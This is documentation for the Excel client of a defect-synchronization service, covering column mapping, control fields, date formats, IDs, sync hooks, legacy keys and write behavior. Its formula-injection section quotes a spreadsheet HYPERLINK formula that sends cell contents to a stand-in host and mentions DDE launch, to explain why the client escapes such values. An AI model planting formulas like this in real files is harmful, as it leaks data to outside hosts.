---
sidebar_position: 3
title: Excel Client
---
# Excel Client

The Excel client reads and writes defects directly from spreadsheet and delimited text files — `.xlsx`, `.xls`, `.csv`, `.tsv` and `.txt`. Instead of mapping defects to a fixed schema, it maps each defect field to a **column number** in an existing file, so it can be pointed at spreadsheets that are already in use.

---

## Overview

Each project maps to a subdirectory under the configured `excel_file_path`. The client picks the **first file in that directory whose extension matches `file_type`** (alphabetically sorted).

```
excel/                     <- excel_file_path
├── project_1/
│   └── car_config.xls     <- file_type = ".xls"
└── project_2/
    └── defects.xlsx       <- file_type = ".xlsx"
```

:::note
`excel_file_path` points at the **root directory**, not at a single file. Project names in TestBench correspond to the subdirectory names.

Only subdirectories the service account may read are offered as projects, and — unless the project is `readonly` — write to as well, as the legacy connector did. A subdirectory left out for that reason is named in the log.
:::

Within the file, one row is one defect. The row and column layout is described entirely through configuration:

| Config option                  | Meaning                                 |
| ------------------------------ | --------------------------------------- |
| `defects_data_header_line`   | Row containing the column headers       |
| `defects_data_starting_line` | First row containing defect data        |
| `*_column_no`                | 1-based column number of a defect field |

A minimal sheet with the default column numbers looks like this:

|             | A (1)   | B (2)                 | C (3)      | D (4)      | E (5)       | F (6)                       | G (7)  |
| ----------- | ------- | --------------------- | ---------- | ---------- | ----------- | --------------------------- | ------ |
| **1** | ID      | Title                 | References | Discoverer | Last edited | Description                 | Status |
| **2** | BUG0001 | Login fails on Safari | TC-1,TC-2  | jdoe       | 2026-01-14  | Clicking login does nothing | open   |

---

## When to use the Excel client

- Defects already live in a spreadsheet maintained by hand or exported from another tool.
- The file layout cannot be changed, but its columns can be mapped.
- You are migrating from the legacy DMProxy Excel connector and want to reuse its `.properties` file. See [Legacy `.properties` configuration](#legacy-properties-configuration).

---

## Requirements

The Excel client is an **optional** component. Install it with:

```bash
pip install "testbench-defect-service[excel]"
```

Or when installing from source:

```bash
pip install -e ".[excel]"
```

This installs `pandas`, `openpyxl` (for `.xlsx`) and `xlrd` (for `.xls`). The service refuses to start if the Excel client is configured but the extra is missing.

:::note
The Excel client is not bundled in the [ready-to-use executable](../getting-started/installation.md#option-1-ready-to-use-executable). Use the Python installation for Excel-based setups.
:::

### Supported file formats

| Format    | Read | Write | Engine                        |
| --------- | ---- | ----- | ----------------------------- |
| `.xlsx` | ✅   | ✅    | openpyxl                      |
| `.xls`  | ✅   | ❌    | xlrd                          |
| `.csv`  | ✅   | ✅    | pandas                        |
| `.txt`  | ✅   | ✅    | pandas (uses`separator`)    |
| `.tsv`  | ✅   | ✅    | pandas (tab-separated, fixed) |

:::warning
Legacy `.xls` files are **read-only**, and that has to be a decision: `file_type = ".xls"` requires `readonly = true` — set globally, in the project's `[projects.<name>]` block or in its `<Project>.properties`. Without it, or with `readonly = false`, the service does not start (for a `<Project>.properties`, requests for that project fail with the same message). The startup log and banner show such a source as `read-only (.xls)`. To sync both ways instead, convert the workbooks with [`migrate workbook --config`](../cli.md#migrate-workbook), which also switches `file_type` to `.xlsx`.
:::

---

## Configuration

Add the following to your `config.toml` to enable the Excel client:

```toml
# config.toml
[testbench-defect-service]
client_class       = "testbench_defect_service.clients.ExcelDefectClient"
client_config_path = "config.toml"

[testbench-defect-service.client_config]
system_name                = "Excel"
excel_file_path            = "examples/excel"
file_type                  = ".xlsx"
worksheet_name             = "Defects"
readonly                   = false
simple_date_format         = "yyyy-MM-dd HH:mm:ss"
defects_data_header_line   = 1
defects_data_starting_line = 2
attributes                 = ["title", "status"]

# Column layout (1-based column numbers)
id_column_no          = 1
title_column_no       = 2
references_column_no  = 3
discoverer_column_no  = 4
lastedit_column_no    = 5
description_column_no = 6

# Status / priority / classification live in control fields
[[testbench-defect-service.client_config.control_fields]]
name          = "status"
column_number = 7
values        = ["open", "in_progress", "closed"]
```

### Configuration settings

**Identity**

| Option          | Type   | Description                                                                                          | Required | Default             |
| --------------- | ------ | ---------------------------------------------------------------------------------------------------- | -------- | ------------------- |
| `system_name` | String | Display name shown in TestBench. Must match the name in the DMProxy properties file or during setup. | No       | `"DefectService"` |
| `system_version` | String | When set, TestBench describes the system as `<system_name> - <system_version>`, as with the legacy connector. Otherwise the description is `Excel Defect Manager`. | No | — |

**Storage**

| Option              | Type   | Description                                                                                                                                                                   | Required               | Default             |
| ------------------- | ------ | ----------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ---------------------- | ------------------- |
| `excel_file_path` | String | Root directory containing one subdirectory per project.                                                                                                                       | **Yes**          | —                  |
| `file_type`       | String | Extension of the defect file inside each project directory, including the dot (`".xlsx"`, `".xls"`, `".csv"`, `".tsv"`, `".txt"`). Any other value is rejected at startup; `".xls"` requires `readonly = true`. | **Yes**          | —                  |
| `worksheet_name`  | String | Worksheet to read. Ignored for delimited files. When omitted, the first **visible** sheet is used. When the named sheet is missing or hidden, the first visible sheet is used instead and a warning is reported. | No                     | first visible sheet |
| `separator`       | String | Single character separating values in`.csv` / `.txt` files. `.tsv` always uses a tab.                                                                                   | For`.csv` / `.txt` | —                  |
| `escape_formulas` | Boolean | In `.csv` / `.tsv` / `.txt` files, write a value that Excel would run as a formula with a leading `'`. See [Formula injection](#formula-injection). | No | `true` |
| `delete_mode` | String | How a delete changes an `.xlsx` workbook: `"clear"` empties the defect's row, `"remove"` takes the row out. Delimited files always lose the row. See [Writing behavior](#writing-behavior). Legacy spelling `deleteMode`. | No | `"clear"` |

:::warning
`file_type` has no usable default. If it is not set, every project lookup fails with `No file_type configured for project '<name>'`.
:::

:::note
`separator` applies to `.csv` and `.txt` only and must be a single character; a longer value fails the operation. When it is omitted, a comma is used — for the header row, the data rows and writes alike. A `.tsv` file always uses a tab and ignores `separator`.
:::

**Layout**

| Option                         | Type    | Description                                                                                  | Required | Default |
| ------------------------------ | ------- | -------------------------------------------------------------------------------------------- | -------- | ------- |
| `defects_data_header_line`   | Integer | 1-based row number of the header row.                                                        | No       | `1`   |
| `defects_data_starting_line` | Integer | 1-based row number of the first data row. Rows between the header and this line are skipped. | No       | `2`   |

**Column mapping** (all 1-based; `0` disables the field)

| Option                    | Type    | Defect field    | Required      | Default |
| ------------------------- | ------- | --------------- | ------------- | ------- |
| `id_column_no`          | Integer | `id`          | **Yes** | `1`   |
| `title_column_no`       | Integer | `title`       | No            | `2`   |
| `references_column_no`  | Integer | `references`  | No            | `3`   |
| `discoverer_column_no`  | Integer | `reporter`    | No            | `4`   |
| `lastedit_column_no`    | Integer | `lastEdited`  | No            | `5`   |
| `description_column_no` | Integer | `description` | No            | `6`   |

The `id` column is mandatory: if the configured column number lies outside the file, the import fails. Missing optional columns produce a warning and the field stays empty.

An empty row — one where every configured column is blank — is skipped during import and reported as a single warning per synchronization. In an `.xlsx` workbook with `delete_mode = "clear"` it is not reported, because that is what a delete leaves behind. Empty rows are kept in the file: they are not removed when defects are created, updated or deleted. In `.csv`, `.tsv` and `.txt` files this includes a completely blank line.

`defects_data_header_line` and `defects_data_starting_line` are line numbers as Excel or a text editor shows them, so blank lines count. In a file whose header is on line 1, whose line 2 is blank and whose data starts on line 3, set `defects_data_starting_line = 3`.

A row the service cannot identify — one that has content but no defect ID, or one whose ID is also used by another row — is reported as an import error and skipped, while every other defect in the file still synchronizes. Such a row is never silently dropped: the report is what keeps a skipped row from quietly losing a defect. Like empty rows, these rows stay in the file untouched by later creates, updates and deletes, so they remain available to repair.

**Query & fields**

| Option             | Type           | Description                                                                                                                                                                                    | Required | Default                           |
| ------------------ | -------------- | ---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | -------- | --------------------------------- |
| `attributes`     | List           | Fields shown in the extended defect view. Use logical field names (`title`, `status`, `description`, …) or user-defined attribute names.                                                | No       | `["title", "status"]`           |
| `control_fields` | List of tables | Columns whose values are restricted to a fixed list, optionally with a transition workflow. Required for`status`, `priority` and `classification`. See [Control fields](#control-fields). | No       | `[]`                            |
| `udfs`           | List of tables | User-defined attributes. See[User-defined attributes](#user-defined-attributes-udfs).                                                                                                           | No       | `[]`                            |

**Values & formatting**

| Option                       | Type    | Description                                                                                                      | Required | Default        |
| ---------------------------- | ------- | ---------------------------------------------------------------------------------------------------------------- | -------- | -------------- |
| `simple_date_format`       | String  | Date format of the last-edited column, in Java`SimpleDateFormat` notation. See [Date handling](#date-handling). | No       | — (automatic) |
| `references_separator`     | String  | Separates multiple references inside the references cell.                                                        | No       | `","`        |
| `id_prefix`                | String  | Prefix of generated defect IDs.                                                                                  | No       | `"BUG"`      |
| `defect_id_digit_numbers`  | Integer | Number of digits the numeric part of a generated ID is padded to.                                                | No       | `4`          |
| `defect_id_starting_value` | String  | Number the first generated ID uses while the file has no ID matching`id_prefix`.                               | No       | `"1"`        |

**Behavior**

| Option       | Type    | Description                                                               | Required | Default   |
| ------------ | ------- | ------------------------------------------------------------------------- | -------- | --------- |
| `readonly` | Boolean | When`true`, all write operations (create, update, delete) are rejected. Must be set to `true` for `.xls` files. | No       | `false` |

**Performance**

| Option                              | Type  | Description                                                      | Required | Default  |
| ----------------------------------- | ----- | ---------------------------------------------------------------- | -------- | -------- |
| `buffer_max_age_minutes`          | Float | How long a parsed file stays in memory.`0` disables buffering. | No       | `1440` |
| `buffer_max_size_mib`             | Float | Total memory budget for buffered files.`0` disables buffering. | No       | `1024` |
| `buffer_cleanup_interval_minutes` | Float | How often the background cleanup thread runs.`0` disables it.  | No       | `1`    |

See [Buffering](#buffering) for details.

**Advanced**

| Option       | Type  | Description                                                                             | Required | Default |
| ------------ | ----- | --------------------------------------------------------------------------------------- | -------- | ------- |
| `commands` | Table | Scripts run before and after a sync. See[Sync hooks](#sync-hooks).                       | No       | —      |
| `projects` | Table | Per-project configuration overrides. See[Per-project overrides](#per-project-overrides). | No       | `{}`  |

---

## Control fields

`status`, `priority` and `classification` are **not** configured as plain column numbers. They are declared as control fields, which combines the column number with the list of allowed values:

```toml
# config.toml
[[testbench-defect-service.client_config.control_fields]]
name          = "status"
column_number = 7
values        = ["open", "in_progress", "blocked", "closed"]

[[testbench-defect-service.client_config.control_fields]]
name          = "priority"
column_number = 8
values        = ["low", "medium", "high"]

[[testbench-defect-service.client_config.control_fields]]
name          = "classification"
column_number = 9
values        = ["bug", "change_request"]
```

| Field             | Type           | Description                                                                                                                                                                       |
| ----------------- | -------------- | --------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| `name`          | String         | Field name as shown to and sent back by TestBench. It is passed on exactly as written here.                                                                                     |
| `column_number` | Integer        | 1-based column of the field in the file.                                                                                                                                          |
| `values`        | List           | Allowed values. Presented as a dropdown in TestBench.                                                                                                                             |
| `transitions`   | List of tables | Allowed changes to this field's value. Omit to allow any change. Each entry needs`from_state` and `to_state`, and both must appear in `values` when `values` is declared. |

TestBench tells the service at sync time which attribute it uses for status, priority and classification. Each of those attribute names must match a control field `name`. The one exception: `class` and `classification` address the same control field, whichever of the two names it was configured with — the legacy connector's sample configuration says `class`, so a TestBench project set up against it keeps working unchanged.

- **No matching control field** — the import is rejected with `sync attribute '<name>' for '<field>' is not configured in the Excel control fields`.
- **Value outside `values`** — create and update are rejected with the list of allowed values. A row in the file with such a value, or with the cell empty, is skipped with an `IMPORT_ERROR` that names the field and its values; the rest of the file still synchronizes. A control field with an empty `values` list accepts any value.

### Transitions

By default any change to a control field's value is allowed. Declaring
transitions restricts updates to an explicit workflow:

```toml
[[testbench-defect-service.client_config.control_fields]]
name          = "status"
column_number = 7
values        = ["open", "in_progress", "blocked", "closed"]
transitions   = [
    { from_state = "open",        to_state = "in_progress" },
    { from_state = "in_progress", to_state = "closed" },
]
```

An update that changes the value to a state without a matching transition is
rejected with an `INVALID_ATTRIBUTES` error for that defect, naming the control
field; nothing is written. Updates that leave the value unchanged are always
allowed.

Every `from_state` and `to_state` must be one of the field's `values`. A state
outside that list is a configuration error and the service refuses to start —
unless `values` is empty, in which case there is nothing to validate against
and the check is skipped.

:::note
Transitions are only checked on **update**, not when a defect is created.
:::

:::warning[Deprecated]
A top-level `transitions` list is still honoured, but applies to `status` only
and cannot be validated against the field's `values`. Move it into the `status`
control field. If both are present, the nested list wins. The configuration
wizard no longer offers it — it asks for transitions per control field only, and
leaves an already configured top-level list untouched.
:::

---

## User-defined attributes (UDFs)

Custom columns are exposed to TestBench as user-defined attributes:

```toml
# config.toml
[[testbench-defect-service.client_config.udfs]]
name     = "Customer"
column   = 10
type     = "STRING"
required = false

[[testbench-defect-service.client_config.udfs]]
name       = "Regression"
column     = 11
type       = "BOOLEAN"
required   = true
trueValue  = "yes"
falseValue = "no"
```

| Field                          | Type                          | Description                                                                                               |
| ------------------------------ | ----------------------------- | --------------------------------------------------------------------------------------------------------- |
| `name`                       | String                        | Field name as it appears in TestBench. Also usable in`attributes`.                                      |
| `column`                     | Integer                       | 1-based column number of the field.                                                                       |
| `type`                       | `"STRING"` \| `"BOOLEAN"` | Data type of the field.                                                                                   |
| `required`                   | Boolean                       | Whether the field is mandatory. See below.                                                                |
| `value`                      | String                        | Fallback value used when the column is not present in the file.                                           |
| `trueValue` / `falseValue` | String                        | Cell values representing`true` / `false` for `BOOLEAN` fields. Default to `"true"` / `"false"`. |

`BOOLEAN` values are translated in both directions: cells matching `trueValue` are read as `true`, cells matching `falseValue` as `false`, and writes convert `true` / `false` back to `trueValue` / `falseValue`. An empty cell is unset. A cell that holds anything else is never taken for `false`: the attribute is left out of that defect, a warning names the value, and the cell stays as it is in the file. A cell matches a label regardless of case and surrounding spaces (`" Yes"` matches `yes`), and a real Excel `TRUE` / `FALSE` cell is read as `true` / `false` whatever the labels are.

A `STRING` attribute that is `required`, or that TestBench marks as a must field, must end up with a value. A create that sends it empty or without a value, or an update that empties it, is refused with an `INVALID_ATTRIBUTES` error and nothing is written. The error lists every required attribute of the defect that has no value and says why it is required: set in this configuration, or a must field in TestBench. `required` is reported to TestBench as the attribute's must field, but TestBench does not apply it when it imports attributes: tick *Must field* for the imported attribute in the project's defect settings yourself. An update that sends no value keeps the cell, so a filled cell is enough there. An attribute TestBench sends that is not configured here has no column: the rest of the defect is written, and an `INVALID_ATTRIBUTES` warning names the attribute.

When TestBench sends an attribute without a value, the cell is left as it is; an empty value clears the cell. In an `.xlsx` file, a value that is a plain number is written as a number when the cell — or, for a new row, the cell above it — already holds a number, so sums and filters in Excel keep working. Everywhere else values are written as text.

---

## Date handling

`simple_date_format` uses Java `SimpleDateFormat` patterns, as the legacy connector did. The pattern is translated letter group by letter group, and the same translation is used to read text dates, to write the last-edited value and as the display format of an `.xlsx` date cell:

| Pattern                   | Meaning                                                    | Example                       |
| ------------------------- | ---------------------------------------------------------- | ----------------------------- |
| `yyyy` / `yy`             | Year                                                       | `2026` / `26`                 |
| `MM` / `M`                | Month as a number, padded / not padded                     | `08` / `8`                    |
| `MMM` / `MMMM`            | Month name, short / full                                   | `Aug` / `August`              |
| `dd` / `d`                | Day                                                        | `03` / `3`                    |
| `EEE` / `EEEE`            | Weekday, short / full                                      | `Mon` / `Monday`              |
| `HH` / `hh`               | Hour (24 h / 12 h)                                         | `14` / `02`                   |
| `a`                       | AM / PM, for `hh`                                          | `PM`                          |
| `mm`                      | Minute                                                     | `05`                          |
| `ss`                      | Second                                                     | `09`                          |
| `SSS`                     | Millisecond                                                | `250`                         |
| `'text'`                  | Literal text; `''` is a single quote                       | `'T'` → `T`                   |

Other characters, such as `-`, `.`, `:` and spaces, are taken literally. Any other letter — `z`, `Z`, `X`, `G`, `w`, `u` and so on — stops the service at startup with an error naming it; put literal letters in single quotes. Names of months and weekdays follow the language of the machine running the service. A pattern without any hour or `MM` reads `mm` as the month, so the common slip `yyyy-mm-dd` keeps reading dates.

```toml
simple_date_format = "yyyy-MM-dd HH:mm:ss"
```

Parsing behavior:

- A real date cell in an Excel file is read with its full time of day, whatever format the column is displayed in. `simple_date_format = "dd.MM.yyyy"` therefore does not cut the time off.
- For text — delimited files, or Excel cells formatted as text — the configured format is tried first.
- If a text value does not match, the client falls back to automatic date detection and reports a single warning per sync.
- If a value cannot be parsed at all, or the cell is empty, the row is skipped with an `IMPORT_ERROR`, as the legacy connector did. Standing in the current time would make the defect look freshly changed on every sync, so it would win over every change made in TestBench.
- Values without a timezone are the **local time of the machine running the service**, as they were for the legacy connector. A value that carries its own UTC offset keeps it.

Writing the last-edited value:

- In an `.xlsx` file it is written as a date cell holding the local date and time, displayed in `simple_date_format` (or `yyyy-mm-dd hh:mm:ss` when none is configured).
- In a delimited file it is written as text in `simple_date_format`, in local time. A date-only format can only store the day there; include `HH:mm:ss` if changes within a day matter. Without a configured format an ISO timestamp with its UTC offset is written.

Setting `lastedit_column_no = 0` disables change timestamps for the whole client, and TestBench then treats every defect as potentially changed. Rows are then not checked for a date.

TestBench asks once, for the whole client, whether defects carry change timestamps. A project can therefore move the last-edited column, but it cannot switch the timestamps on or off: a `[projects.<name>]` block that sets `lastedit_column_no` to `0` while the global value is above `0` (or the other way round) is rejected at startup, and a `<Project>.properties` file that does so makes the project fail when it is read.

---

## Defect IDs

IDs are generated on create as `<id_prefix><number>`, where the number is the highest existing numeric suffix plus one, zero-padded to `defect_id_digit_numbers`:

```toml
id_prefix                 = "BUG"
defect_id_digit_numbers   = 4
defect_id_starting_value  = "1"
```

With the settings above, the first defect becomes `BUG0001`, the next `BUG0002`. IDs that do not start with `id_prefix` are ignored when determining the next number. Whitespace between the prefix and the number does not matter for that: a file numbered `Bug 0117` continues with 118 whether the prefix is `"Bug "` or `"Bug"` — but the new ID is built from the prefix exactly as configured, so keep the trailing space if the IDs have one.

When the next number no longer fits into `defect_id_digit_numbers`, creating a defect fails with an error instead of handing out a longer ID. Raise the digit count to continue.

`defect_id_starting_value` decides where numbering begins while no ID in the file matches `id_prefix` — set it to `"500"` and the first defect becomes `BUG0500`. It is consulted for that first ID only: as soon as the file carries matching IDs, the next one continues from the highest of them, so raising the value later never renumbers a project that is already in use. A value that is not a number is ignored with a warning and numbering starts at 1.

On import an ID must be `id_prefix` followed by exactly `defect_id_digit_numbers` digits, with optional spaces in between — the check the legacy connector made. With the settings above `BUG0007` and `BUG 0007` are imported; `BUG7`, `BUG00007` and `ISSUE0007` are skipped with an `IMPORT_ERROR`. A digit count of `0` accepts a number of any length. An ID numbered below `defect_id_starting_value` is imported with an `IMPORT_WARNING`.

If the file has rows with IDs but **not one** of them is in this format, the synchronization fails with a general `NO_DEFECT_FOUND` error that names the expected format and the first ID found. In that case `id_prefix` or `defect_id_digit_numbers` almost certainly does not match the file — a removed setting falls back to the defaults `"BUG"` and `4`, and the prefix is case-sensitive. A file with no defects yet is not affected.

:::warning
Defect IDs must be unique and non-empty. A row with an empty ID, and every row sharing an ID with another row, is reported as an import error and skipped — the rest of the file still synchronizes. An update or delete aimed at an ID that several rows use is refused rather than applied to one of them, because the others would stay behind as stale copies of the same defect. Do not renumber existing IDs — TestBench uses the ID to track defect identity across syncs.
:::

---

## Buffering

Parsing a large spreadsheet on every request is expensive, so parsed files are kept in memory:

- A buffered file is reused as long as its modification time on disk is unchanged, so edits made outside the service are picked up automatically.
- Entries older than `buffer_max_age_minutes` are dropped by a background thread that runs every `buffer_cleanup_interval_minutes`.
- When the total buffer exceeds `buffer_max_size_mib`, the least recently used entries are evicted until 80 % of the limit is reached.
- Setting `buffer_max_age_minutes` or `buffer_max_size_mib` to `0` disables buffering entirely and reads the file on every request.

---

## Per-project overrides

Any top-level option can be overridden for a specific project. The one limit is `lastedit_column_no`: a project can move the column but not switch change timestamps on or off (see [Date handling](#date-handling)).

```toml
# config.toml
[testbench-defect-service.client_config.projects.project_1]
file_type          = ".xls"
readonly           = true
worksheet_name     = "Defects 2026"
simple_date_format = "dd.MM.yyyy"

[[testbench-defect-service.client_config.projects.project_1.control_fields]]
name          = "status"
column_number = 5
values        = ["open", "closed"]
```

The project key must match the subdirectory name under `excel_file_path`. Options that are not overridden fall back to the global values.

### `<Project>.properties` beside the data

A project directory may also carry a file named exactly like the project. If it
exists it is read as an override — there is no option to switch it on:

```
excel_file_path/
├── project_1/
│   ├── project_1.properties   ← optional override, picked up automatically
│   └── defects.xlsx
└── project_2/                 ← no file, global config used as-is
    └── defects.xlsx
```

```properties
# project_1/project_1.properties
fileType=.xls
readOnly=true
worksheetName=Defects 2026
controlFields=status
status.columnNo=5
status.value=open,closed
```

Both the modern key names and the [legacy ones](#legacy-properties-configuration)
work, including the composite forms (`controlFields`, `udf.attrN.*`,
`<field>.transitionN`).

Settings are layered nearest-last: global config, then the
`[…client_config.projects.<name>]` table, then `<Project>.properties`. The file
sits next to the data it describes, so it wins where both name the same key;
keys it does not mention keep the value from the layer below.

The file is re-read on each request, so edits take effect without a restart. If
it cannot be read or a value is invalid, the whole file is skipped, a warning is
logged, and the project keeps its configured values.

The file must not configure [sync hooks](#sync-hooks). It lives in the data
folder, and more people may be able to write there than to the service
configuration. A hook named in it would run under the service's account. If the
file contains a `presync.*` or `postsync.*` key, every request for that project
fails with an error that names the key, until the key is removed. Configure a
project's hooks in the `[…client_config.projects.<name>.commands]` table
instead.

:::note

Only `<Project>.properties` is picked up — `<Project>.toml` is not. The name must
match the directory exactly, including case. Since `.properties` is a Java format,
`\` is an escape character in values: write paths as `C:/path/x` or `C:\\path\\x`.
The file is read as ISO-8859-1, as Java read it, unless it is valid UTF-8.

:::

---

## Sync hooks

A script can be run before and after each sync — for example to check out the
workbook from version control and check it back in afterwards:

```toml
# config.toml
[testbench-defect-service.client_config.commands.presync]
scheduled = "C:\\scripts\\checkout-workbook.bat"
manual    = "C:\\scripts\\checkout-workbook.bat"

[testbench-defect-service.client_config.commands.postsync]
scheduled = "C:\\scripts\\checkin-workbook.bat"

# Per-project override
[testbench-defect-service.client_config.projects.project_1.commands.presync]
scheduled = "C:\\scripts\\project-1-checkout.bat"
```

`scheduled`, `manual` and `partial` select the script by sync type. The script
must be a `.bat`, `.sh` or `.exe` file. The service waits for it to finish
before continuing.

A value is read in one of two ways:

- **A bare script path** — may contain spaces, needs no quoting. The script is
  called with the project name and the sync type as its two arguments.
- **A command line** — the script followed by its own arguments, each quoted
  where it contains a space. The script is called with exactly those arguments,
  and an argument `%1` is replaced by the full path of the project's defect
  file. This is the form the legacy connector used:

  ```toml
  manual = '"C:\scripts\export.bat" "%1" "--verbose"'
  ```

Every `%1` in the arguments is replaced, also inside an argument such as
`--file=%1`. The defect file is only looked up when an argument asks for it.

**A failed hook stops the sync.** This covers an unsupported extension, a
missing script, an unbalanced quote, a non-zero exit code, a hook still running
after `timeout_seconds` (default 600), and a `%1` for a project that has no
defect file. The service then answers TestBench with HTTP `424`, and TestBench
reports the sync as failed. After a failed pre-sync hook TestBench does not
sync at all. The legacy connector behaved the same way.

Sync hooks can only be set in the service configuration. A `commands` key, or
any `presync.*` or `postsync.*` key, in a [`<Project>.properties`](#projectproperties-beside-the-data)
file is refused. See that section.

A project's `commands` table replaces the global one for that project rather
than merging with it. See [Pre/post sync commands](../configuration.md#prepost-sync-commands)
for the shared reference.

---

## Legacy `.properties` configuration

The client accepts the key names used by the legacy DMProxy Excel connector, so an existing `.properties` file can be reused as-is:

:::tip
To convert the file into a regular `config.toml` instead of pointing at it, run
`testbench-defect-service migrate --from <file>.properties` — see the
[Migration guide](../migration.md).
:::

```toml
# config.toml
[testbench-defect-service]
client_class       = "testbench_defect_service.clients.ExcelDefectClient"
client_config_path = "excel_config.properties"
```

```properties
# excel_config.properties
systemName=Excel
excelFilePath=C:\\defects\\excel
fileType=.xlsx
worksheetName=Defects
simpleDateFormat=yyyy-MM-dd
defects.header.line=1
defects.data.startingLine=2
defect.id.columnNo=1
defect.title.columnNo=2
defect.references.columnNo=3
defect.discoverer.columnNo=4
defect.lastedit.columnNo=5
defect.description.columnNo=6
defect.references.separator=,
defect.id.prefix=BUG
defect.id.digitNumber=4

controlFields=status,priority
status.columnNo=7
status.value=open,in_progress,closed
priority.columnNo=8
priority.value=low,medium,high

status.transition.number=2
status.transition1=open-in_progress
status.transition2=in_progress-closed

udf.attr.number=1
udf.attr1.name=Customer
udf.attr1.column=10
udf.attr1.type=STRING
udf.attr1.required=false
```

### Key mapping

| Legacy key                       | TOML option                         |
| -------------------------------- | ----------------------------------- |
| `systemName`                   | `system_name`                     |
| `systemVersion`                | `system_version`                  |
| `excelFilePath`                | `excel_file_path`                 |
| `worksheetName`                | `worksheet_name`                  |
| `fileType`                     | `file_type`                       |
| `simpleDateFormat`             | `simple_date_format`              |
| `separator`                    | `separator`                       |
| `defects.header.line`          | `defects_data_header_line`        |
| `defects.data.startingLine`    | `defects_data_starting_line`      |
| `defect.id.columnNo`           | `id_column_no`                    |
| `defect.title.columnNo`        | `title_column_no`                 |
| `defect.references.columnNo`   | `references_column_no`            |
| `defect.discoverer.columnNo`   | `discoverer_column_no`            |
| `defect.lastedit.columnNo`     | `lastedit_column_no`              |
| `defect.lastedited.columnNo`   | `lastedit_column_no`              |
| `defect.description.columnNo`  | `description_column_no`           |
| `defect.references.separator`  | `references_separator`            |
| `defect.id.prefix`             | `id_prefix`                       |
| `defect.id.digitNumber`        | `defect_id_digit_numbers`         |
| `defect.id.startingValue`      | `defect_id_starting_value`        |
| `bufferMaxAgeMinutes`          | `buffer_max_age_minutes`          |
| `bufferMaxSizeMiB`             | `buffer_max_size_mib`             |
| `bufferCleanupIntervalMinutes` | `buffer_cleanup_interval_minutes` |

Structured settings are reassembled from their numbered legacy keys:

| Legacy pattern                                                                                           | Becomes                                                                                                                                             |
| -------------------------------------------------------------------------------------------------------- | --------------------------------------------------------------------------------------------------------------------------------------------------- |
| `controlFields`, `<field>.columnNo`, `<field>.value`                                               | one`control_fields` entry per listed field, under the name it has in the file. Both lists are split at `separator`, as the connector split them (at `,` when `separator` is not set). A listed field without `<field>.columnNo` is an error that names it |
| `<field>.transition<n>` or `<state>.transition<n>` with a `from-to` value                             | one`transitions` entry on the control field named by the prefix. A state prefix (`New.transition1=New-InProgress`, the connector's own spelling) goes to the field `status.controlfield.name` names, or without that key to the first field listing the state among its `values`; a prefix that is neither is logged and ignored. State names may contain `-`: a state-keyed entry leaves the state its key names (`In-Progress.transition1=In-Progress-Done`), a field-keyed one is split where both sides are values of the field. A value that fits no pair of states, or more than one, is an error |
| `status.controlfield.name`                                                                           | names the control field that receives the `<state>.transition<n>` entries |
| `presync.<type>.command`, `postsync.<type>.command` (`scheduled`, `manual`, `partial`)             | the `commands` table; the command line is kept as written, including its arguments and `%1`. See [Sync hooks](#sync-hooks) |
| `udf.attr<n>.name`, `.column`, `.type`, `.required`, `.value`, `.trueValue`, `.falseValue` | one`udfs` entry each                                                                                                                              |

:::note
Both spellings work in either file format — a `.toml` file may use the legacy key names and a `.properties` file may use the new ones. Where both are present, the new key wins.
:::

---

## Writing behavior

A write touches the **one row** it is about:

- **Create** appends a row below the last one, filling the mapped columns.
- **Update** writes the mapped columns of that defect's row. A field TestBench does not send keeps its cell; the ID cell is never rewritten.
- **Delete** in an `.xlsx` workbook empties every cell of the defect's row, including columns the client does not map, and leaves the empty row in place (`delete_mode = "clear"`, the default). Formulas, merged cells, charts and names that refer to rows below keep pointing at the right rows. With `delete_mode = "remove"` the row is taken out and the rows below move up; openpyxl does not adjust anything that refers to them. In `.csv`, `.tsv` and `.txt` files the row is always taken out, since nothing in them refers to rows.
- **Text longer than 255 characters** in the title, reporter, status, priority or classification reaches TestBench cut to 252 characters plus `...`, the most it holds. When an update sends that shortened text back unchanged, the cell keeps its full text.
- **Leading and trailing spaces** are removed from every value when the file is read, so an update writes the value back without them.

Every other row keeps its cells exactly as they were, with their types: a date stays a date and a number a number. Columns that are not part of the mapping and other worksheets are left untouched. A header cell is only filled in when it is empty.

The changed file is first written next to the original as `<defect file>.tmp` and then put in its place in one step, so a write that fails — for example because the workbook is open in Excel — leaves the original file as it was.

The new file keeps the permissions of the one it replaces:

- **Windows** — the file's access control list (ACL) is kept, including entries set on the file itself. No extra privilege is needed.
- **Linux / macOS** — the mode bits are kept. The owner and group are kept only where the service account may set them. Otherwise the file now belongs to the service account, and a warning is logged.
- **Symlinks** — if the defect file is a symlink, the file it points to is updated, and the link stays.
- **Hard links** — other hard links to the file keep the old content. A warning is logged.

:::warning
Rewriting an `.xlsx` file with openpyxl does not preserve everything Excel can store. Charts, images, pivot tables and conditional formatting can be lost, and a formula in a cell that is written is replaced by the written value. With `delete_mode = "remove"`, deleting a row does not adjust merged cells or formulas that refer to the rows below it. Keep a backup of production files, or set `readonly = true` for workbooks that contain more than a defect table.
:::

### Formula injection

Anyone who can file a defect in TestBench decides what ends up in the cells. A
title such as `=HYPERLINK("http://example.com/?"&B5,"Details")` would become a
link in Excel that sends the content of other cells to that address. In a CSV
file, a value can even start a program through DDE. The client therefore never
writes a value as a formula:

- **`.xlsx`** — every text value is stored as a text cell, unchanged. Excel
  shows `=1+1` as `=1+1`, not as `2`.
- **`.csv` / `.tsv` / `.txt`** — a value that starts with `=`, `+`, `-`, `@`, a
  tab or a carriage return gets a leading `'`, unless it is a plain number such
  as `-5`. Excel then shows it as text. The client removes the `'` again when it
  reads the file, so TestBench sees the value it sent. A `'` in front of
  anything else, such as `'quoted`, is left as it is.

Set `escape_formulas = false` if another program reads the delimited file and
must see the values exactly as sent. Only do this if the file is never opened
in Excel. The option can also be set per project.

### Concurrent writers

Each create, update and delete reads the file, changes one row and writes the whole file back. For the duration of that sequence the client holds an exclusive lock on the file, so two writers cannot both start from the same content and silently drop one of the two changes.

The lock is enforced by the operating system, which makes it effective across worker processes (`server.single_process = false` starts one worker per core), across two service instances, and across machines that mount the same share. It lives in a `<defect file>.lock` sidecar next to the defect file, created on the first write and then left in place; the lock itself is released as soon as the write finishes or the process ends. A write that cannot take the lock within 30 seconds fails with a protocol error asking the user to run the synchronization again.

:::note
